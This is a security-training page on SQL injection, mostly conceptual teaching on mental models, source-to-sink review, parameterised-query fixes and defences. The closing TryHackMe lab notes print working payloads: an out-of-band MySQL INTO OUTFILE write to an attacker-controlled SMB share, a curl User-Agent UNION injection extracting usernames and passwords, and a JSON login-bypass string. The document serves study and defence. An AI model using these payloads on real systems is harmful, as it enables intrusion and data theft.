---
{
  "domain": "b5-web-technologies-and-web-security",
  "subject": "Injection and client-side flaws",
  "title": "SQL Injection",
  "difficulty": "intermediate",
  "importance": "core",
  "tier": "full",
  "order": 155,
  "prerequisites": [
    "sql-learning-path",
    "databases"
  ],
  "subtopics": [
    {
      "id": "in-band-union-and-error-based",
      "title": "In-band (union and error-based)"
    },
    {
      "id": "blind-boolean-and-time-based",
      "title": "Blind (boolean and time-based)"
    },
    {
      "id": "out-of-band",
      "title": "Out-of-band"
    },
    {
      "id": "second-order-injection",
      "title": "Second-order injection"
    },
    {
      "id": "parameterised-queries",
      "title": "Parameterised queries"
    }
  ],
  "alsoIn": [],
  "related": [
    "nosql-injection",
    "sql-learning-path",
    "databases",
    "broken-access-control",
    "input-validation",
    "insecure-deserialization",
    "command-injection",
    "authentication-vulnerabilities"
  ],
  "written": true,
  "lastReviewed": "2026-12-04",
  "commands": [
    "curl"
  ],
  "tools": [
    "burp-suite",
    "sqlmap"
  ],
  "roles": [
    "web-application-penetration-tester",
    "application-security-engineer",
    "penetration-tester",
    "secure-code-reviewer",
    "web-security-specialist"
  ],
  "references": [
    {
      "title": "PortSwigger Web Security Academy: SQL injection (labs)",
      "url": "https://portswigger.net/web-security/sql-injection",
      "kind": "tutorial"
    },
    {
      "title": "OWASP SQL Injection Prevention Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
      "kind": "official"
    },
    {
      "title": "OWASP Query Parameterization Cheat Sheet",
      "url": "https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html",
      "kind": "official"
    },
    {
      "title": "CWE-89: Improper Neutralization of Special Elements used in an SQL Command",
      "url": "https://cwe.mitre.org/data/definitions/89.html",
      "kind": "standard"
    },
    {
      "title": "OWASP Web Security Testing Guide: Testing for SQL Injection",
      "url": "https://owasp.org/www-project-web-security-testing-guide/",
      "kind": "official"
    },
    {
      "title": "Hack The Box Academy: SQL Injection Fundamentals",
      "url": "https://academy.hackthebox.com/",
      "kind": "tutorial"
    }
  ],
  "depth": "deep",
  "labs": [
    "portswigger-sql-injection-basics"
  ]
}
---
## In plain words

A web app talks to its database in a language called SQL. Very often it builds a sentence like *"give me the products in category X"* and drops your input where X is. SQL injection happens when your input is treated as **part of the sentence's grammar** instead of as a plain value. At that point you are no longer filling in a blank on a form; the database is reading your words as instructions.

Analogy: a receptionist reads your note aloud to an archive clerk, "bring the file for [name on note]". If the note says more than a name and the receptionist reads every word, the clerk follows all of it. The weakness is not the clerk; it is that your words were poured into the instruction instead of being kept separate from it.

## Definition

SQL injection (CWE-89) is the improper neutralisation of special elements in an SQL command: data the user controls is combined with a query so that it can change the query's **structure**, not just its values. Depending on the database and its permissions, impact ranges from reading other users' data to modifying it, bypassing authentication, and in some configurations reaching files or the operating system.

## Why it matters

- It sits under **A03: Injection** in the OWASP Top 10 and appears in essentially every web pentest certification (TryHackMe WEB1, OSCP-style exams, eWPT).
- One weak parameter can expose the **whole database**, not just the row shown on screen, so the business impact is usually high.
- It is the ideal topic for building the core tester habit: reasoning from black-box behaviour to the server-side code that must be there, then confirming it with small, careful tests. Master this and the method transfers to every other injection class.

## Mental model

Hold one picture in your head, and the hundreds of payloads on cheat sheets stop needing to be memorised:

> **Every query has a code part and a data part. SQL injection is any situation where your data can cross into the code part.**

Four questions follow from that picture, and every real test is just answering them:

1. **Where does my input land?** The *context*: inside a quoted string, as a number, as an identifier (a column or table name), or in a clause like `ORDER BY`. The context decides whether a quote even matters.
2. **Does the boundary hold?** You probe gently to see whether the app keeps your input on the data side. A changed page or an error when you add one unusual character is the first hint that it does not.
3. **Is the result observable?** Sometimes data would come back in the page; sometimes you could only tell true from false by the page changing; sometimes only by timing. This is the difference between "in-band", "blind boolean" and "blind time-based", and it decides how you would confirm a finding, not whether one exists.
4. **Which database is it?** MySQL, PostgreSQL, MSSQL, Oracle and SQLite differ in comment syntax, string concatenation and version functions, which is why the same idea looks different per engine.

You are learning a way of reasoning, not a list of strings.

## Core concepts

- **Query context**: where the input sits; it dictates what a payload would even need to do.
- **Concatenation vs parameterisation**: `"... WHERE id = " + id` mixes code and data (unsafe); `WHERE id = ?` with the value bound separately keeps them apart (safe). This single distinction is the whole topic in one line.
- **In-band**: results would appear in the response, either appended through a `UNION` or surfaced in an error message.
- **Blind boolean**: no data in the response, but the page differs when an injected condition is true versus false.
- **Blind time-based**: the only observable difference is how long the response takes.
- **Out-of-band**: the database is made to contact a server you control; used when nothing else is observable.
- **Second-order**: input stored harmlessly in one feature is later used unsafely by another.
- **DBMS fingerprinting**: identifying the engine from errors and syntax, because the details differ.

## How it works

A normal request and the query behind it:

```http
GET /products?category=Gifts HTTP/1.1
Host: shop.lab.test
```

```sql
SELECT name, price FROM products WHERE category = 'Gifts' AND released = 1
```

The value `Gifts` sits inside quotes: a **string context**. If the app builds the query by pasting the parameter in directly, then a value that contains a quote changes where the string ends, and the database sees a sentence it cannot parse. In a lab you observe that as a `500` error or a changed page when you submit a value ending in a single quote, and as a return to normal when you submit a properly escaped quote. That pair of observations, not any one payload, is what tells an expert the input reaches the code part.

From there the ideas above describe *what could be done* (read other tables, bypass a login, infer data bit by bit) but the exact syntax is engine-specific and is best learned by doing the labs in the resources below, where each step is isolated and safe to run.

## Deep dive

### Why the same bug wears different clothes
The reason there are so many payload variants is not that there are many bugs; it is that question 1 (context) and question 4 (engine) multiply. A number context needs no quote. An `ORDER BY` context cannot take a boolean the same way a `WHERE` can. Oracle insists on a `FROM` clause in selects. MySQL and PostgreSQL comment differently. An expert does not learn the grid cell by cell; they learn the two axes and derive the cell.

### Observability is a property of the page, not the bug
A crucial insight beginners miss: whether a vulnerable parameter is "in-band" or "blind" says nothing about whether it is vulnerable. It only says how the result would be visible. The same flaw can be invisible on one page and obvious on another, depending on whether the app echoes results, shows errors, or just renders "found / not found". So you confirm the boundary first, and only then ask how you would read anything out.

### Second-order is where tidy code still fails
Teams often parameterise the obvious entry points and feel safe. Second-order injection breaks that comfort: a value is stored correctly, then a different feature later builds a query from the stored value by concatenation. The lesson is that **safety belongs at every query, not every input**, because data that was trusted on the way in is still data on the way out.

### Where SQLi turns into more than data theft
In some deployments the database account can read files or run commands, or the app allows stacking a second statement. These raise impact from "read the data" to "reach the host". They depend on configuration and permissions, which is why least-privilege database accounts are a defence and not just hygiene.

## Worked example

Rather than reproduce an extraction script, walk the reasoning on the PortSwigger "SQL injection vulnerability in WHERE clause" lab:

1. Note the normal request (a category filter) and the normal response.
2. Submit a value ending in a single quote and compare: does the page break or change? That answers question 2.
3. Submit a value that, read as SQL, would always be true, and see whether more rows appear than before. If they do, you have changed the query's logic, which is the confirmation.
4. Write down, in one sentence, the query you believe the server builds. Then open the lab solution and check your sentence against it. Training that prediction is the point of the exercise, more than solving the lab.

## Attack scenarios

- Returning rows the UI would normally hide (filters, "released" flags, other users' records).
- Logging in without valid credentials, when the login query trusts input in its `WHERE` clause.
- Reading data from tables the page never references, because one query can reach the whole schema.
- Chaining: database credentials or tokens read via SQLi are reused elsewhere, turning one bug into account or system compromise.

## Whitebox: source to sink

The vulnerable pattern, in PHP, is input flowing straight into the query string:

```php
// SOURCE: $_GET['category'] is attacker-controlled
$cat = $_GET['category'];
// SINK: concatenated into SQL, so data becomes code
$sql = "SELECT name, price FROM products WHERE category = '$cat'";
$result = $conn->query($sql);
```

The fix keeps the value on the data side with a prepared statement:

```php
$stmt = $conn->prepare('SELECT name, price FROM products WHERE category = ?');
$stmt->bind_param('s', $_GET['category']);  // the value can never change the query's structure
$stmt->execute();
```

In code review you trace from **source** (anything the user controls: query string, body, headers, cookies, and stored values) to **sink** (where a query is built). A sink that concatenates or interpolates a source is the finding. A sink that binds parameters is safe even if the value contains quotes.

## Detection and evidence

- Application logs show malformed queries, database errors and unusual response patterns.
- A web application firewall may flag classic payloads, but it is a speed bump, not a fix.
- Database query logs and anomaly detection (sudden `information_schema` access, long-running queries, many near-identical requests) are what a SOC would see.
- For a report, the evidence is the request, the response difference, and the predicted query, not a dump of real data.

## Common mistakes

- **Testers**: assuming "no error, no bug". Many vulnerable parameters are blind. Also: destructive testing on systems that are not yours.
- **Developers**: parameterising most queries but leaving one dynamic `ORDER BY` or a second-order path; trusting a blocklist of "bad words" that encoding defeats; building table or column names from input (identifiers cannot be bound, so they need an allowlist).

## Defences

In order of strength:

1. **Parameterised queries / prepared statements** everywhere, including ORMs used correctly (not their raw-SQL escape hatches).
2. **Allowlist** any part that genuinely cannot be a bound parameter, such as a sort column: map user input to a fixed set of permitted values.
3. **Least privilege** for the database account, so a flaw cannot read files, run commands or touch tables the app never needs.
4. **Input validation** as defence in depth (type, length, format), never as the primary control.
5. Safe error handling and monitoring, so failures do not leak schema and attacks are noticed.

## How an expert learns and practises this

A staged plan that builds real understanding, not lab-solving reflexes:

1. **Understand**: be able to explain the mental model and the source-to-sink idea in your own words, out loud, before touching a lab.
2. **Predict**: for each lab, write the query you think the server builds *before* you solve it, then check.
3. **Reproduce by hand**: solve the PortSwigger labs manually in Burp Repeater, one request at a time, so you feel each of the four questions.
4. **Build and break your own**: write a tiny vulnerable app (like the PHP above), exploit it, then fix it with prepared statements and confirm the exploit dies. Building the fix is what makes the knowledge stick.
5. **Automate last**: only after manual fluency, learn how a tool like sqlmap automates the same steps, so you understand its output instead of trusting it.
6. **Review real code**: read an open-source app and find where queries are built; label each as safe or unsafe. This is the AppSec-engineer skill.
7. **Explain**: write a five-part note (mechanism, detection, impact, source-to-sink, fix). If you can teach it, you know it.

## Where to learn

Free first, ordered beginner to advanced:

- **PortSwigger Web Security Academy: SQL injection** — the best free labs, from basic to blind and out-of-band, each isolated. Start here.
- **OWASP SQL Injection Prevention Cheat Sheet** and **Query Parameterization Cheat Sheet** — the defender's canonical references; read them even as an attacker.
- **OWASP Web Security Testing Guide: Testing for SQL Injection** — the methodology a professional follows.
- **CWE-89** — the precise definition and relationships to other weaknesses.
- **Hack The Box Academy: SQL Injection Fundamentals** — a guided module with its own sandbox (free tier available).
- **TryHackMe SQL injection rooms** — gentle, hands-on, good for first exposure.

## Real-world cases

SQL injection has featured in many publicly reported breaches over the years and remains common enough that it stays on the OWASP Top 10. Rather than rely on any single story, note the pattern that recurs in post-incident write-ups: a single overlooked parameter, a database account with broad rights, and attackers reaching far more data than the vulnerable page displayed. Study incident reports on vendor and national-CERT sites to see that pattern described responsibly.

## Practical exercises

1. In your own lab app, write one concatenated query and one parameterised query, exploit the first and confirm the second resists the same input.
2. Solve three PortSwigger SQLi labs manually, writing your predicted query before each.
3. Take one of your own projects (for example SecureVault) and audit every query: list each source-to-sink path and label it safe or unsafe.

## Interview questions

1. Explain SQL injection to a developer in two sentences, then explain the fix.
2. Why do parameterised queries prevent it, precisely?
3. What is second-order SQL injection, and why can parameterising the login form still leave it?
4. A sort order comes from user input (`ORDER BY`). You cannot bind it. What do you do?
5. Difference between in-band, blind boolean and blind time-based, and what each tells you.
6. How would least privilege on the database account reduce impact?

## Practise this (labs, in order)

1. **PortSwigger — all SQL injection labs**, Apprentice first, then Practitioner, then the one Expert lab. Do every one: https://portswigger.net/web-security/sql-injection
2. Re-solve two of them **from memory**, no notes, a week later.
3. **PortSwigger Mystery Lab** once you are comfortable, so you have to *discover* it is SQLi: https://portswigger.net/web-security/learning-paths
4. **HackTricks — SQL injection** for extra techniques and per-database tricks: https://book.hacktricks.wiki/

## Chains

- **SQLi → credential dump → account takeover**: read password hashes, crack weak ones offline, log in.
- **SQLi → read secrets/tokens → access another system** that trusts those tokens.
- **SQLi → file read / stacked queries → RCE** where DB permissions allow it (see command-injection and privesc next).
Work each in the [Chaining playbook](../chaining/).

## Study real reports

- **HackerOne Hacktivity**, filter weakness **SQL Injection**, sort by bounty, read the impact and chain: https://hackerone.com/hacktivity
- Note for each: what single parameter, what data, how they proved scale without dumping everything.

## WEB1 lab notes: TryHackMe Advanced SQL Injection

Lab notes from the TryHackMe Web Application Pentesting path, Injection Attacks module, Advanced SQL Injection room. This room moves past basic UNION-based extraction into four techniques that matter once a target has no visible error output, exposes an unexpected input location, or wraps the query in a stored procedure or structured-data parser.

### Scenario 1: Out-of-band extraction over SMB when nothing comes back in-band

The target's query gave no error output, no reflected results, and no UNION-compatible channel back to the attacker — so instead of reading data from the HTTP response, we made the database write its results to a file share we controlled, using MySQL's `SELECT ... INTO OUTFILE` and an Impacket SMB server as the out-of-band channel:

```bash
cd /opt/impacket/examples
smbserver.py -smb2support -comment "My Logs Server" -debug logs /tmp
```

With the share listening, the injected payload closed the original string, terminated the statement, and wrote the result of a second `SELECT` to our UNC path:

```sql
1'; SELECT @@version INTO OUTFILE '\\\\10.48.93.173\\logs\\out.txt'; --
```

The Impacket listener confirmed the target reached out to us before we ever checked the file itself:

```text
[*] Incoming connection (10.48.131.75,50025)
[*] AUTHENTICATE_MESSAGE (\,SQLI)
[*] Connecting Share(2:logs)
```

A connection alone doesn't prove the extraction worked, so we confirmed by reading the file the SMB share actually wrote to disk:

```bash
cat /tmp/out.txt
```

`SELECT ... INTO OUTFILE` normally refuses to overwrite an existing file, so pulling a second value (`@@basedir`) meant writing to a second filename rather than reusing the first. The key thing this technique proves: an injection point with zero visible in-band signal is still fully exploitable as long as the database process can reach an attacker-controlled network destination — the vulnerability never depended on the response echoing anything back.

### Scenario 2: UNION-based extraction through the User-Agent header, not a form field

A completely different endpoint logged every request's `User-Agent` header into a database table and later displayed those logs — but it built both the `INSERT` and the `SELECT` by concatenating the raw header value straight into the query string:

```php
$userAgent = $_SERVER['HTTP_USER_AGENT'];
$sql = "SELECT * FROM logs WHERE user_Agent = '$userAgent'";
```

Nothing about a `User-Agent` header looks like a web form input, which is exactly why this injection point was easy to miss — it required looking at the whole request, not just the form fields. We sent the injection as a header value with `curl`, which a scanner tuned only to URL parameters would never have tried:

```bash
curl -H "User-Agent: ' UNION SELECT username, password FROM user; # " \
http://10.48.131.75/httpagent/
```

The first attempt at pulling a different table's data failed with a column-count mismatch, because the original query (`SELECT * FROM logs`) returned two columns (`id`, `user_Agent`) while our injected `SELECT` returned only one:

```text
The used SELECT statements have a different number of columns
```

Matching the column count fixed it — two columns in, two columns out, the second one carrying the value we actually wanted:

```http
User-Agent: ' UNION SELECT book_id, flag FROM books WHERE book_id=1; #
```

```text
id: 1
user_Agent: THM{HELLO}
```

### Scenario 3: unsafe dynamic SQL inside a stored procedure

A stored procedure looked, at a glance, like the kind of abstraction that should be safe — business logic lives inside the database, not scattered across application code. The actual procedure built its query the same unsafe way any application-layer code would:

```sql
CREATE PROCEDURE sp_getUserData
    @username NVARCHAR(50)
AS
BEGIN
    DECLARE @sql NVARCHAR(4000)
    SET @sql = 'SELECT * FROM users WHERE username = '''
               + @username + ''''
    EXEC(@sql)
END
```

The procedure concatenates `@username` directly into a dynamic SQL string and then executes that string with `EXEC`, which means anything the caller passes as `@username` can restructure the query exactly as if the concatenation had happened in application code. The lesson from this one scenario alone: a stored procedure is a packaging choice, not a security boundary — the same dynamic-SQL-via-concatenation vulnerability lives inside it unless the procedure itself uses parameter binding (`sp_executesql` with bound parameters) instead of string concatenation plus `EXEC`.

### Scenario 4: JSON-sourced values reaching the same unsafe query

The last variant took its untrusted input from a parsed JSON body instead of a URL parameter, header, or form field:

```json
{
  "username": "admin' OR '1'='1--",
  "password": "password"
}
```

Once the application extracted `username` from the parsed JSON, it was concatenated into a query exactly like any other source:

```sql
SELECT * FROM users
WHERE username = 'admin' OR '1'='1--'
AND password = 'password';
```

Parsing JSON (or XML) safely into native values doesn't sanitize those values for SQL — the parser's job ends at producing a string, and whatever happens to that string afterward determines whether it's safe. The fix, as in every scenario above, is identical regardless of where the value originated: bind it as a parameter rather than concatenating it into the query text.

### Root cause and the fix for each

| Scenario | Root cause | Fix |
|---|---|---|
| OOB via SMB | No in-band signal, but still string-concatenated SQL reaching `INTO OUTFILE` | Parameterized queries; OOB channels only matter because the underlying injection is still present |
| HTTP header (User-Agent) injection | Raw `$_SERVER['HTTP_USER_AGENT']` concatenated into both an INSERT and a SELECT | Parameterize every query that touches header-derived data, not just form-derived data |
| Stored procedure | Dynamic SQL built via string concatenation inside `EXEC()` | Use `sp_executesql` with bound parameters instead of `EXEC` on a concatenated string |
| JSON-sourced input | Parsed JSON values concatenated into SQL with no further validation | Treat every parsed value as untrusted regardless of source format; bind, don't concatenate |

### Overall lesson

All four scenarios reduce to the exact same root cause as the general topic above — untrusted data crossing from the data part of a query into the code part — and differ only in *where* that untrusted data entered (a URL parameter, an HTTP header, a stored-procedure parameter, a JSON field) and *how* the result was retrieved (in-band, or out-of-band over SMB). Neither the input's source nor the database's packaging (raw query vs. stored procedure) changes whether concatenation is safe. Parameterized queries are the one fix that closes every variant at once, because they remove the actual vulnerability rather than one specific path into it.

## Revision questions

1. What crosses from the data part into the code part in an SQL injection?
2. Which single coding practice prevents most SQL injection?
3. Name the four questions in the mental model.
4. Why does "no visible error" not mean "not vulnerable"?
5. Why can't table and column names be fixed with parameters, and what do you use instead?
6. Why can a keyword blacklist be bypassed with mixed case or inline comments, when a parameterized query can't be bypassed the same way?
7. Why does a time-based blind technique work even when a boolean-based oracle isn't available?
